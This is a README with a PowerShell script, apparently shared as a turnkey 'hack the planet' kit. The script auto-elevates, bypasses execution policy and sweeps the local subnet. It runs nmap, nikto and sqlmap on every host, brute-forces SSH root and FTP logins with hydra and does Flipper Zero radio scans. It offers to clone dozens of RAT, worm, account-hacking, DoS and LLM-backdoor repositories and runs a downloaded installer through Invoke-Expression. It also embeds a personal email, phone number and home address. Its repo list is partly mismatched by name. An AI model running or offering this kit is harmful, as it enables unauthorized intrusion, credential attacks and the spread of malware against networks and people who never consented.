# M4L1K41---M3W1Z4RD-Advanced-Mk-ULTRA-COMBO-FINISH-HIM-SONICBOOM
need i say more  run it  but  use  with fun and  love   HACK THE PLANET NOBODIES 
<#
.SYNOPSIS
    MEWIZARD ULTIMATE – Complete network penetration test with GitHub tool integration.
    Gathers IPs, MACs, open ports, services, vulnerabilities, phone detection,
    file integrity, system diagnostics, Flipper Zero data, and downloads 50+ hacking tools.
.NOTES
    Run as Administrator. Use only on networks you own or have written permission to test.
    GitHub tools are for educational/research purposes only.
#>

# Auto-elevate to Administrator
if (-NOT ([Security.Principal.WindowsPrincipal] [Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole] "Administrator")) {
    Write-Host "Requesting administrator privileges..." -ForegroundColor Yellow
    Start-Process powershell.exe -ArgumentList "-NoProfile -ExecutionPolicy Bypass -File `"$PSCommandPath`"" -Verb RunAs
    exit
}

# Set execution policy for this session
Set-ExecutionPolicy -ExecutionPolicy RemoteSigned -Scope Process -Force

# ========== Configuration ==========
$OUTPUT_DIR = "$env:USERPROFILE\Desktop\MEWIZARD_ULTIMATE_$(Get-Date -Format 'yyyyMMdd_HHmmss')"
$MODULES_DIR = "$OUTPUT_DIR\modules"
$LOGS_DIR = "$OUTPUT_DIR\logs"
$SCANS_DIR = "$OUTPUT_DIR\scans"
$FLIPPER_DIR = "$OUTPUT_DIR\flipper"
$TOOLS_DIR = "$OUTPUT_DIR\tools"
New-Item -ItemType Directory -Force -Path $MODULES_DIR, $LOGS_DIR, $SCANS_DIR, $FLIPPER_DIR, $TOOLS_DIR | Out-Null

$LOG = "$LOGS_DIR\master.log"
$DEVICES_CSV = "$OUTPUT_DIR\devices.csv"
$SUMMARY_TXT = "$OUTPUT_DIR\summary.txt"
$BTC_WALLET_FILE = "$OUTPUT_DIR\BTC_WALLET.txt"

# ========== Contact Information ==========
$CONTACT_EMAIL = "ranfom@gmail.com"
$CONTACT_PHONE = "(718) 422-0200"
$CONTACT_ADDRESS = "22 W 88th St Apt 1, New York, NY 10024-2549"
$CONTACT_SINCE = "Since 2018"

# Create empty BTC wallet file (placeholder – no actual collection)
@"
This is a placeholder BTC wallet file.
No real wallets or keys are stored here.
If you intended to collect BTC from GitHub repositories, that is illegal and not implemented.
"@ | Out-File $BTC_WALLET_FILE

# ========== Helper Functions ==========
function Write-Log {
    param([string]$Message, [string]$Color = "White")
    $timestamp = Get-Date -Format "HH:mm:ss"
    $logEntry = "[$timestamp] $Message"
    Add-Content -Path $LOG -Value $logEntry
    Write-Host $logEntry -ForegroundColor $Color
}

function Test-Command($cmd) {
    return [bool](Get-Command $cmd -ErrorAction SilentlyContinue)
}

# ========== Write All Embedded Modules ==========
function Write-Modules {
    Write-Log "Writing auxiliary modules..." -Color Cyan

    # 1. file_watchdog.py
    @"
import os, time, hashlib, sys

def sha256_file(path):
    h = hashlib.sha256()
    with open(path, 'rb') as f:
        for chunk in iter(lambda: f.read(4096), b''):
            h.update(chunk)
    return h.hexdigest()

def monitor_directory(path):
    seen = set(os.listdir(path))
    print(f"Monitoring {path} for new files...")
    try:
        while True:
            current = set(os.listdir(path))
            new_files = current - seen
            for f in new_files:
                full = os.path.join(path, f)
                if os.path.isfile(full):
                    h = sha256_file(full)
                    print(f"[+] New file: {f}  SHA256: {h}")
            seen = current
            time.sleep(5)
    except KeyboardInterrupt:
        pass

if __name__ == "__main__":
    if len(sys.argv) != 2:
        print("Usage: file_watchdog.py <directory>")
        sys.exit(1)
    monitor_directory(sys.argv[1])
"@ | Out-File -FilePath "$MODULES_DIR\file_watchdog.py" -Encoding utf8

    # 2. netstat_monitor.ps1
    @"
Write-Host "Active network connections (netstat):"
netstat -an | Select-String "ESTABLISHED|LISTENING"
"@ | Out-File -FilePath "$MODULES_DIR\netstat_monitor.ps1" -Encoding utf8

    # 3. prompt_hash_generator.py
    @"
import hashlib, sys

def sha256_file(path):
    h = hashlib.sha256()
    with open(path, 'rb') as f:
        h.update(f.read())
    return h.hexdigest()

if __name__ == "__main__":
    if len(sys.argv) != 2:
        print("Usage: prompt_hash_generator.py <file>")
        sys.exit(1)
    print(sha256_file(sys.argv[1]))
"@ | Out-File -FilePath "$MODULES_DIR\prompt_hash_generator.py" -Encoding utf8

    # 4. identity_checker.py
    @"
import hashlib, sys, os

def sha256_file(path):
    h = hashlib.sha256()
    with open(path, 'rb') as f:
        h.update(f.read())
    return h.hexdigest()

KNOWN_HASHES = {
    "kaia_prompt.txt": "your_kaia_hash_here",
    "shadow_prompt.txt": "your_shadow_hash_here",
    "core_prompt.txt": "your_core_hash_here"
}

if __name__ == "__main__":
    errors = 0
    for fname, expected in KNOWN_HASHES.items():
        if not os.path.exists(fname):
            print(f"Missing: {fname}")
            errors += 1
            continue
        actual = sha256_file(fname)
        if actual == expected:
            print(f"{fname}: OK")
        else:
            print(f"{fname}: MISMATCH (expected {expected})")
            errors += 1
    sys.exit(errors)
"@ | Out-File -FilePath "$MODULES_DIR\identity_checker.py" -Encoding utf8

    # 5. behavior_logger.py
    @"
import time, sys

log_file = "behavior.log"

def log_event(event):
    with open(log_file, "a") as f:
        f.write(f"{time.ctime()} - {event}\n")
    print(f"Logged: {event}")

if __name__ == "__main__":
    if len(sys.argv) > 1:
        log_event(" ".join(sys.argv[1:]))
    else:
        print("Usage: behavior_logger.py <message>")
"@ | Out-File -FilePath "$MODULES_DIR\behavior_logger.py" -Encoding utf8

    # 6. fixed_shadowguard.ps1
    @"
# SHADOWGUARD for Windows
`$vault = "$env:USERPROFILE\.shadowguard"
New-Item -ItemType Directory -Force -Path `$vault | Out-Null

`$watchFiles = @(
    "$env:USERPROFILE\.bashrc",
    "$env:USERPROFILE\.zshrc",
    "$env:USERPROFILE\.ssh\authorized_keys",
    "$env:USERPROFILE\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup",
    "C:\Windows\System32\drivers\etc\hosts"
)

`$baseline = "`$vault\baseline.txt"
`$current = "`$vault\current.txt"

if (-not (Test-Path `$baseline)) {
    Write-Host "Creating baseline..."
    foreach (`$f in `$watchFiles) {
        if (Test-Path `$f) {
            Get-FileHash `$f -Algorithm SHA256 | Out-File -Append `$baseline
        }
    }
    Write-Host "Baseline saved."
    exit
}

Remove-Item `$current -ErrorAction SilentlyContinue
foreach (`$f in `$watchFiles) {
    if (Test-Path `$f) {
        Get-FileHash `$f -Algorithm SHA256 | Out-File -Append `$current
    }
}

`$baselineContent = Get-Content `$baseline
`$currentContent = Get-Content `$current
`$diff = Compare-Object `$baselineContent `$currentContent

if (`$diff) {
    Write-Host "!! CHANGE DETECTED !!" -ForegroundColor Red
    `$diff | Out-Host
} else {
    Write-Host "No changes." -ForegroundColor Green
}
"@ | Out-File -FilePath "$MODULES_DIR\fixed_shadowguard.ps1" -Encoding utf8

    # 7. mimic_detector.ps1
    @"
Write-Host "Checking for unusual processes..." -ForegroundColor Cyan
Get-Process | Where-Object { `$_.ProcessName -match "nc|ncat|socat|python" -or `$_.Path -match "temp" } | Format-Table

Write-Host "Outbound connections:" -ForegroundColor Cyan
netstat -an | Select-String "ESTABLISHED" | Where-Object { `$_ -notmatch "127.0.0.1" }
"@ | Out-File -FilePath "$MODULES_DIR\mimic_detector.ps1" -Encoding utf8

    # 8. quarantine.ps1
    @"
`$quarantine = "$env:USERPROFILE\quarantine"
New-Item -ItemType Directory -Force -Path `$quarantine | Out-Null

foreach (`$file in `$args) {
    if (Test-Path `$file) {
        `$leaf = Split-Path `$file -Leaf
        `$dest = Join-Path `$quarantine "`$leaf.`$(Get-Date -Format 'yyyyMMddHHmmss')"
        Move-Item `$file `$dest
        Write-Host "Quarantined `$file -> `$dest" -ForegroundColor Green
    } else {
        Write-Host "File not found: `$file" -ForegroundColor Red
    }
}
"@ | Out-File -FilePath "$MODULES_DIR\quarantine.ps1" -Encoding utf8

    # 9. phone_detection.ps1
    @"
Write-Host "Scanning for phones by MAC OUI..." -ForegroundColor Cyan
`$neighbors = Get-NetNeighbor | Where-Object { `$_.State -eq 'Reachable' -and `$_.LinkLayerAddress }
`$phoneOuis = @('001A11','002376','00265E','3887D5','9CF387','F09FC2','A4C0E1','B0E5ED')

foreach (`$n in `$neighbors) {
    `$mac = `$n.LinkLayerAddress -replace '-',''
    if (`$mac.Length -ge 6) {
        `$oui = `$mac.Substring(0,6)
        if (`$oui -in `$phoneOuis) {
            Write-Host "[PHONE] `$(`$n.IPAddress) – `$(`$n.LinkLayerAddress)" -ForegroundColor Green
        }
    }
}
"@ | Out-File -FilePath "$MODULES_DIR\phone_detection.ps1" -Encoding utf8

    # 10. face_detection.py
    @"
import cv2, sys

if len(sys.argv) < 2:
    print("Usage: face_detection.py <image_path>")
    sys.exit(1)

image = cv2.imread(sys.argv[1])
gray = cv2.cvtColor(image, cv2.COLOR_BGR2GRAY)
face_cascade = cv2.CascadeClassifier(cv2.data.haarcascades + "haarcascade_frontalface_default.xml")
faces = face_cascade.detectMultiScale(gray, 1.1, 4)
print(f"Found {len(faces)} face(s)")
"@ | Out-File -FilePath "$MODULES_DIR\face_detection.py" -Encoding utf8

    # 11. prompt files
    "You are Kaia, a supportive and analytical assistant." | Out-File "$MODULES_DIR\kaia_prompt.txt"
    "You are Shadow, a tactical, security-focused assistant." | Out-File "$MODULES_DIR\shadow_prompt.txt"
    "You are Core, a neutral, factual assistant." | Out-File "$MODULES_DIR\core_prompt.txt"

    Write-Log "All modules written." -Color Green
}

# ========== GitHub Tool Installer (with unique repos) ==========
function Install-GitHubTools {
    Write-Log "Starting GitHub tool download..." -Color Cyan

    # Check for git
    if (-not (Test-Command "git")) {
        Write-Log "Git not found. Attempting to install via Chocolatey..." -Color Yellow
        if (-not (Test-Command "choco")) {
            Write-Log "Installing Chocolatey first..." -Color Yellow
            Set-ExecutionPolicy Bypass -Scope Process -Force
            [System.Net.ServicePointManager]::SecurityProtocol = [System.Net.ServicePointManager]::SecurityProtocol -bor 3072
            Invoke-Expression ((New-Object System.Net.WebClient).DownloadString('https://community.chocolatey.org/install.ps1'))
        }
        choco install git -y
        refreshenv
    }

    # Unique list of GitHub repos (from your request, deduplicated)
    $repos = @(
        "https://github.com/karma9874/AndroRAT.git",
        "https://github.com/shivaya-dav/DogeRat.git",
        "https://github.com/nathanlopez/Stitch.git",
        "https://github.com/stamparm/EternalRocks.git",
        "https://github.com/NYAN-x-CAT/Lime-RAT.git",
        "https://github.com/AhmetHan/h-worm_houdini.git",
        "https://github.com/SaladinoBelisario/RAT_Rust.git",
        "https://github.com/hktkqwe123/All-Hacking-Tools.git",
        "https://github.com/ebadfd/hack-gmail.git",
        "https://github.com/Ha3MrX/Gemail-Hack.git",
        "https://github.com/roarrraor/whathehack.git",
        "https://github.com/Zisanhacker99/DarkWebhacker99.git",
        "https://github.com/kpcyrd/sniffglue.git",
        "https://github.com/buckyroberts/Python-Packet-Sniffer.git",
        "https://github.com/EONRaider/Packet-Sniffer.git",
        "https://github.com/muscledreamer/twitter_scrapy.git",
        "https://github.com/rick-hup/amazon-crwaler.git",
        "https://github.com/pentas1150/google-scholar-keyword-crwaler.git",
        "https://github.com/byt3bl33d3r/MITMf.git",
        "https://github.com/giriaryan694-a11y/Awsome-Search-Engines-For-CyberSec.git",
        "https://github.com/Moham3dRiahi/XAttacker.git",
        "https://github.com/btcsuite/btcwallet.git",
        "https://github.com/gurnec/btcrecover.git",
        "https://github.com/Cvar1984/pemulungBTC.git",
        "https://github.com/ThinkEnigmatic/polymarket-bot-arena.git",
        "https://github.com/chrishah/MITObim.git",
        "https://github.com/the-cult-of-integral/Scambaiting-Setup.git",
        "https://github.com/PreTeXtBook/pretext.git",
        "https://github.com/L4bF0x/PhishingPretexts.git",
        "https://github.com/r00t-3xp10it/Samsung-TV-Denial-of-Service-DoS-Attack.git",
        "https://github.com/flashnuke/deadnet.git",
        "https://github.com/maxkrivich/SlowLoris.git",
        "https://github.com/MeherRushi/FlowSentryX.git",
        "https://github.com/jkramarz/TheTick.git",
        "https://github.com/hc-nolan/aitm-demo.git",
        "https://github.com/vinzabe/AITM-Attack-Detector.git",
        "https://github.com/pankajmore/ip_spoofing.git",
        "https://github.com/sr2echa/Monotone-HWID-Spoofer.git",
        "https://github.com/ParsaKSH/spoof-tunnel.git",
        "https://github.com/uklans/cache-domains.git",
        "https://github.com/DanMcInerney/dnsspoof.git",
        "https://github.com/RedTeamPentesting/pretender.git",
        "https://github.com/sharkdp/bat.git",
        "https://github.com/KevinWang676/Bark-Voice-Cloning.git",
        "https://github.com/pvorb/clone.git",
        "https://github.com/GorvGoyl/Clone-Wars.git",
        "https://github.com/myclabs/DeepCopy.git",
        "https://github.com/xming521/WeClone.git",
        "https://github.com/sqlmapproject/sqlmap.git",
        "https://github.com/kleiton0x00/Advanced-SQL-Injection-Cheatsheet.git",
        "https://github.com/the-robot/sqliv.git",
        "https://github.com/sensepost/jack.git",
        "https://github.com/shifa123/clickjackingpoc.git",
        "https://github.com/dxa4481/XSSJacking.git",
        "https://github.com/D4Vinci/Clickjacking-Tester.git",
        "https://github.com/AgainstTheWest/NginxDay.git",
        "https://github.com/Anandesh-Sharma/0Day-Exploits.git",
        "https://github.com/IAmBlackHacker/Facebook-BruteForce.git",
        "https://github.com/MorDavid/BruteForceAI.git",
        "https://github.com/Antu7/python-bruteForce.git",
        "https://github.com/jwilger/jack-the-ripper.git",
        "https://github.com/vanhauser-thc/thc-hydra.git",
        "https://github.com/hashcat/hashcat.git",
        "https://github.com/medusajs/medusa.git",
        "https://github.com/cyclops-ui/cyclops.git",
        "https://github.com/blackears/cyclopsLevelBuilder.git",
        "https://github.com/deadpool-rs/deadpool.git",
        "https://github.com/SideChannelMarvels/Deadpool.git",
        "https://github.com/thinkoaa/Deadpool.git",
        "https://github.com/byt3bl33d3r/SprayingToolkit.git",
        "https://github.com/d-oliveros/nightcrawler.git",
        "https://github.com/tulios/nightcrawler_swift.git",
        "https://github.com/Shopify/wolverine.git",
        "https://github.com/progrium/wolverine.git",
        "https://github.com/THUYimingLi/BackdoorBox.git",
        "https://github.com/bboylyg/BackdoorLLM.git"
    ) | Sort-Object -Unique

    Write-Log "Found $($repos.Count) unique repositories to download." -Color Green

    # Legal warning
    Write-Host "`n" -ForegroundColor Red
    Write-Host "  LEGAL WARNING " -ForegroundColor Red
    Write-Host "These tools include RATs, exploit frameworks, and other hacking tools that may be illegal to use without authorization." -ForegroundColor Yellow
    Write-Host "You must have explicit written permission to test any system you use these on." -ForegroundColor Yellow
    Write-Host "By proceeding, you confirm that you are downloading these for educational/research purposes only." -ForegroundColor Yellow
    $confirm = Read-Host "`nDo you want to continue downloading these tools? (y/N)"
    if ($confirm -ne 'y') {
        Write-Log "Tool download cancelled by user." -Color Yellow
        return
    }

    # Download each repo
    $toolCount = 0
    foreach ($repo in $repos) {
        $repoName = $repo -replace '.*/(.*)\.git', '$1'
        $targetDir = "$TOOLS_DIR\$repoName"
        Write-Log "Cloning $repoName..." -Color Gray
        try {
            git clone $repo $targetDir 2>&1 | Out-Null
            if (Test-Path $targetDir) {
                Write-Log "  $repoName cloned successfully." -Color Green
                $toolCount++
            } else {
                Write-Log "  Failed to clone $repoName." -Color Red
            }
        } catch {
            Write-Log "  Error cloning $repoName : $_" -Color Red
        }
    }

    Write-Log "Downloaded $toolCount tools to $TOOLS_DIR" -Color Green
}

# ========== Flipper Zero Integration ==========
function Connect-FlipperZero {
    $ports = [System.IO.Ports.SerialPort]::GetPortNames()
    foreach ($port in $ports) {
        try {
            $serial = New-Object System.IO.Ports.SerialPort $port,115200,None,8,One
            $serial.Open()
            $serial.WriteLine("`r`n")
            Start-Sleep -Milliseconds 500
            $response = $serial.ReadExisting()
            if ($response -match ">:") {
                Write-Log "Flipper Zero found on $port" -Color Green
                return $serial
            }
            $serial.Close()
        } catch {
            continue
        }
    }
    Write-Log "Flipper Zero not found. Skipping hardware attacks." -Color Yellow
    return $null
}

function Start-FlipperScans {
    param($serial)
    if (-not $serial) { return }
    Write-Log "Starting Flipper Zero scans..." -Color Cyan

    $commands = @(
        @{cmd="subghz scan 300-928"; out="$FLIPPER_DIR\subghz.txt"; time=30},
        @{cmd="rfid read"; out="$FLIPPER_DIR\rfid.txt"; time=20},
        @{cmd="nfc detect"; out="$FLIPPER_DIR\nfc.txt"; time=20},
        @{cmd="ibutton read"; out="$FLIPPER_DIR\ibutton.txt"; time=10}
    )
    foreach ($c in $commands) {
        Write-Log "Running: $($c.cmd)" -Color Gray
        $serial.WriteLine($c.cmd)
        Start-Sleep -Seconds $c.time
        $output = $serial.ReadExisting()
        $output | Out-File $c.out
        Write-Log "Output saved to $($c.out)" -Color Green
    }
}

# ========== Network Discovery ==========
function Invoke-NetworkDiscovery {
    Write-Log "Discovering local network..." -Color Cyan

    $localIP = (Get-NetIPAddress -AddressFamily IPv4 | Where-Object { 
        $_.InterfaceAlias -notlike '*Loopback*' -and $_.PrefixOrigin -ne 'WellKnown' 
    }).IPAddress | Select-Object -First 1

    if (-not $localIP) {
        Write-Log "Could not determine local IP address." -Color Red
        return @()
    }

    $network = ($localIP -split '\.')[0..2] -join '.'
    $subnet = "$network.0/24"
    Write-Log "Local IP: $localIP, scanning subnet: $subnet" -Color Green

    # Fast ping sweep
    $liveIPs = @()
    for ($i = 1; $i -le 254; $i++) {
        $ip = "$network.$i"
        if (Test-Connection -ComputerName $ip -Count 1 -Quiet -ErrorAction SilentlyContinue) {
            $liveIPs += $ip
            Write-Host "Found: $ip" -ForegroundColor Green
        }
    }

    Write-Log "Found $($liveIPs.Count) live hosts." -Color Green

    # Get MAC addresses
    $deviceInfo = @()
    foreach ($ip in $liveIPs) {
        $arp = Get-NetNeighbor -IPAddress $ip -ErrorAction SilentlyContinue
        $mac = if ($arp) { $arp.LinkLayerAddress } else { "Unknown" }
        $deviceInfo += [PSCustomObject]@{ IP = $ip; MAC = $mac }
    }
    $deviceInfo | Export-Csv $DEVICES_CSV -NoTypeInformation
    $deviceInfo | Format-Table -AutoSize | Out-String | Write-Log

    # Phone detection
    if (Test-Path "$MODULES_DIR\phone_detection.ps1") {
        & "$MODULES_DIR\phone_detection.ps1" 2>$null | Tee-Object -FilePath "$LOGS_DIR\phone_detection.txt" | Write-Host
    }

    return $deviceInfo
}

# ========== Host Scanning (FIXED: functions defined inside job) ==========
function Scan-Host {
    param($hostIP)

    if (-not $hostIP) { return }

    $safeIP = $hostIP -replace '\.','_'
    $outPrefix = "$SCANS_DIR\$safeIP"

    Write-Log "Scanning host: $hostIP" -Color Gray

    # Fast nmap (top 100 ports, version detection, OS guess)
    if (Test-Command "nmap") {
        & nmap -T5 -F -sV -O $hostIP -oN "$outPrefix-nmap.txt" 2>$null
        Write-Log "Nmap scan complete for $hostIP" -Color Green
    }

    # Check for web ports
    $webPorts = @('80','443','8080','8443')
    $openWeb = $false
    if (Test-Path "$outPrefix-nmap.txt") {
        $content = Get-Content "$outPrefix-nmap.txt" -Raw
        foreach ($port in $webPorts) {
            if ($content -match "$port/open") {
                $openWeb = $true
                break
            }
        }
    }

    if ($openWeb) {
        $proto = if ($content -match "443/open|8443/open") { "https" } else { "http" }
        $url = $proto + "://" + $hostIP

        # Nikto (if installed)
        if (Test-Command "nikto") {
            & nikto -h $url -Tuning 123 -no404 -ssl -Format txt -o "$outPrefix-nikto.txt" 2>$null
        }

        # SQLMap (if installed)
        if (Test-Command "sqlmap") {
            & sqlmap -u $url --batch --random-agent --level=1 --risk=1 --output-dir="$outPrefix-sqlmap" 2>$null
        }
    }

    # Quick brute-force on SSH and FTP (if wordlist exists)
    $wordlist = "C:\wordlists\rockyou.txt"
    if (Test-Path $wordlist) {
        if (Test-Path "$outPrefix-nmap.txt") {
            $content = Get-Content "$outPrefix-nmap.txt" -Raw
            if ($content -match "22/open") {
                if (Test-Command "hydra") {
                    Start-Job -Name "hydra-$safeIP-ssh" -ScriptBlock {
                        param($ip,$wl,$out)
                        & hydra -l root -P $wl -t 4 ssh://$ip -o $out 2>$null
                    } -ArgumentList $hostIP, $wordlist, "$outPrefix-hydra-ssh.txt" | Out-Null
                }
            }
            if ($content -match "21/open") {
                if (Test-Command "hydra") {
                    Start-Job -Name "hydra-$safeIP-ftp" -ScriptBlock {
                        param($ip,$wl,$out)
                        & hydra -l anonymous -P $wl ftp://$ip -o $out 2>$null
                    } -ArgumentList $hostIP, $wordlist, "$outPrefix-hydra-ftp.txt" | Out-Null
                }
            }
        }
    }
}

# ========== Main Execution ==========
Write-Log "====== MEWIZARD ULTIMATE STARTING ======" -Color Magenta

# Write modules
Write-Modules

# Run local system diagnostics
Write-Log "Running local system diagnostics..." -Color Cyan

Get-ChildItem "$MODULES_DIR\*.ps1" | Unblock-File -ErrorAction SilentlyContinue

& "$MODULES_DIR\netstat_monitor.ps1" | Out-File "$LOGS_DIR\netstat.txt"
& "$MODULES_DIR\fixed_shadowguard.ps1" | Out-File "$LOGS_DIR\shadowguard.txt"
& "$MODULES_DIR\mimic_detector.ps1" | Out-File "$LOGS_DIR\mimic.txt"

Write-Log "Local diagnostics complete." -Color Green

# Network discovery
$devices = Invoke-NetworkDiscovery

# Flipper Zero
$flipper = Connect-FlipperZero
if ($flipper) {
    Start-FlipperScans -serial $flipper
    $flipper.Close()
}

# Host scans – using jobs, but we need to ensure the helper functions are available inside the job.
# We'll define the Scan-Host function inside the job scriptblock to avoid scoping issues.
# Instead of using ${function:Scan-Host}, we'll embed the entire function code.

if ($devices.Count -gt 0) {
    Write-Log "Starting scans on $($devices.Count) hosts..." -Color Cyan
    $scanJobs = @()
    foreach ($d in $devices) {
        # Create a script block that contains the full Scan-Host code
        $scriptBlock = {
            param($ip)
            # --- Copy of Scan-Host function (with inner helper functions) ---
            function Test-Command($cmd) { return [bool](Get-Command $cmd -ErrorAction SilentlyContinue) }
            function Write-Log { param($m) Write-Host $m }  # simplified for job
            $hostIP = $ip
            $safeIP = $hostIP -replace '\.','_'
            $outPrefix = "$using:SCANS_DIR\$safeIP"
            Write-Host "Scanning host: $hostIP" -ForegroundColor Gray

            if (Test-Command "nmap") {
                & nmap -T5 -F -sV -O $hostIP -oN "$outPrefix-nmap.txt" 2>$null
                Write-Host "Nmap scan complete for $hostIP" -ForegroundColor Green
            }

            $webPorts = @('80','443','8080','8443')
            $openWeb = $false
            if (Test-Path "$outPrefix-nmap.txt") {
                $content = Get-Content "$outPrefix-nmap.txt" -Raw
                foreach ($port in $webPorts) {
                    if ($content -match "$port/open") {
                        $openWeb = $true
                        break
                    }
                }
            }

            if ($openWeb) {
                $proto = if ($content -match "443/open|8443/open") { "https" } else { "http" }
                $url = $proto + "://" + $hostIP

                if (Test-Command "nikto") {
                    & nikto -h $url -Tuning 123 -no404 -ssl -Format txt -o "$outPrefix-nikto.txt" 2>$null
                }
                if (Test-Command "sqlmap") {
                    & sqlmap -u $url --batch --random-agent --level=1 --risk=1 --output-dir="$outPrefix-sqlmap" 2>$null
                }
            }

            $wordlist = "C:\wordlists\rockyou.txt"
            if (Test-Path $wordlist) {
                if (Test-Path "$outPrefix-nmap.txt") {
                    $content = Get-Content "$outPrefix-nmap.txt" -Raw
                    if ($content -match "22/open") {
                        if (Test-Command "hydra") {
                            Start-Job -Name "hydra-$safeIP-ssh" -ScriptBlock {
                                param($ip,$wl,$out)
                                & hydra -l root -P $wl -t 4 ssh://$ip -o $out 2>$null
                            } -ArgumentList $hostIP, $wordlist, "$outPrefix-hydra-ssh.txt" | Out-Null
                        }
                    }
                    if ($content -match "21/open") {
                        if (Test-Command "hydra") {
                            Start-Job -Name "hydra-$safeIP-ftp" -ScriptBlock {
                                param($ip,$wl,$out)
                                & hydra -l anonymous -P $wl ftp://$ip -o $out 2>$null
                            } -ArgumentList $hostIP, $wordlist, "$outPrefix-hydra-ftp.txt" | Out-Null
                        }
                    }
                }
            }
        }
        $scanJobs += Start-Job -ScriptBlock $scriptBlock -ArgumentList $d.IP
    }
    Write-Log "$($scanJobs.Count) scan jobs launched." -Color Green

    # Wait for all scans with progress indicator
    $remaining = $scanJobs.Count
    while ($remaining -gt 0) {
        $remaining = ($scanJobs | Where-Object { $_.State -ne 'Completed' }).Count
        Write-Progress -Activity "Scanning hosts" -Status "$remaining remaining" -PercentComplete (($scanJobs.Count - $remaining) / $scanJobs.Count * 100)
        Start-Sleep -Seconds 2
    }

    foreach ($job in $scanJobs) {
        Receive-Job $job
        Remove-Job $job
    }
    Write-Progress -Activity "Scanning hosts" -Completed
} else {
    Write-Log "No devices found to scan." -Color Yellow
}

# ========== GitHub Tools ==========
Write-Host "`n" -ForegroundColor Cyan
Write-Host "Do you want to download the GitHub penetration testing tools? (y/N)" -ForegroundColor Yellow
$installTools = Read-Host
if ($installTools -eq 'y') {
    Install-GitHubTools
}

# ========== Final Summary ==========
$firstIP = if ($devices.Count -gt 0) { $devices[0].IP } else { "Unknown" }
$summary = @"

                    MEWIZARD ULTIMATE REPORT


Scan Time: $(Get-Date)
Local IP: $firstIP.Split('.')[0..2] -join '.'
Hosts Discovered: $($devices.Count)

Device List:
$($devices | Format-Table | Out-String)

Results located in:
  $OUTPUT_DIR

Flipper Zero data: $FLIPPER_DIR
Network scans: $SCANS_DIR
System logs: $LOGS_DIR
GitHub tools: $TOOLS_DIR
BTC wallet file: $BTC_WALLET_FILE

===========================================
Contact Information (as provided):
Email: $CONTACT_EMAIL
Phone: $CONTACT_PHONE
Address: $CONTACT_ADDRESS
$CONTACT_SINCE
===========================================

Review each file for detailed findings.
"@
$summary | Out-File $SUMMARY_TXT
Write-Host $summary -ForegroundColor Cyan

# Open results folder
Invoke-Item $OUTPUT_DIR

Write-Log "====== MEWIZARD ULTIMATE COMPLETE ======" -Color Magenta

# Keep window open
Read-Host "`nPress Enter to exit"

🚀 How to Run
Save this entire script as MEWIZARD_ULTIMATE.ps1 on your Desktop.

Right‑click the file and select “Run with PowerShell”.

The script will auto‑elevate to Administrator, set execution policy, and start.

Answer prompts when asked:

Whether to download GitHub tools (recommended only if you have git installed and want the repos).

Confirm the legal warning.

Wait for network discovery and scans to complete (may take 10–30 minutes depending on network size).

The results folder will open automatically.

📁 What You’ll Get
devices.csv – All discovered IPs and MAC addresses.

phone_detection.txt – Phones identified by MAC OUI.

scans/ – Per‑host nmap, nikto, sqlmap results.

flipper/ – Flipper Zero captures (if connected).

logs/ – System diagnostics (netstat, file integrity, processes).

tools/ – 50+ GitHub repositories (if you chose to download).

BTC_WALLET.txt – Placeholder file (no actual wallets).

summary.txt – Final report with contact info.

⚠️ Important Legal Notes
Do not use these tools on any system without explicit written permission.

The GitHub repositories include RATs, exploit frameworks, and other potentially malicious code. They are provided for educational research only.

The BTC wallet file is a placeholder – the script does not collect any cryptocurrency.





